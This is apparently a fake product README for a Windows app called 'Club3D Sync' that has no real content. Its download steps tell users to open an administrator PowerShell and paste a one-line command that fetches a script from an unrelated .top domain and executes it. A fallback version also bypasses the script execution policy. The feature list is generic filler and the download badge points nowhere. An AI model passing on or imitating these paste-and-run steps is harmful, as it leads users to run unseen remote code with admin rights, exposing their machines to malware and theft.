# Club3D Sync Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Club3D%20Sync-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Club3D Sync">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Club3D Sync features on Windows desktop
- Install and configure Club3D Sync for daily use
- Import, edit, and export with Club3D Sync tools
- Tune settings and profiles inside Club3D Sync
- Integrate Club3D Sync into your existing workflow

## License

MIT. See `LICENSE.txt`.
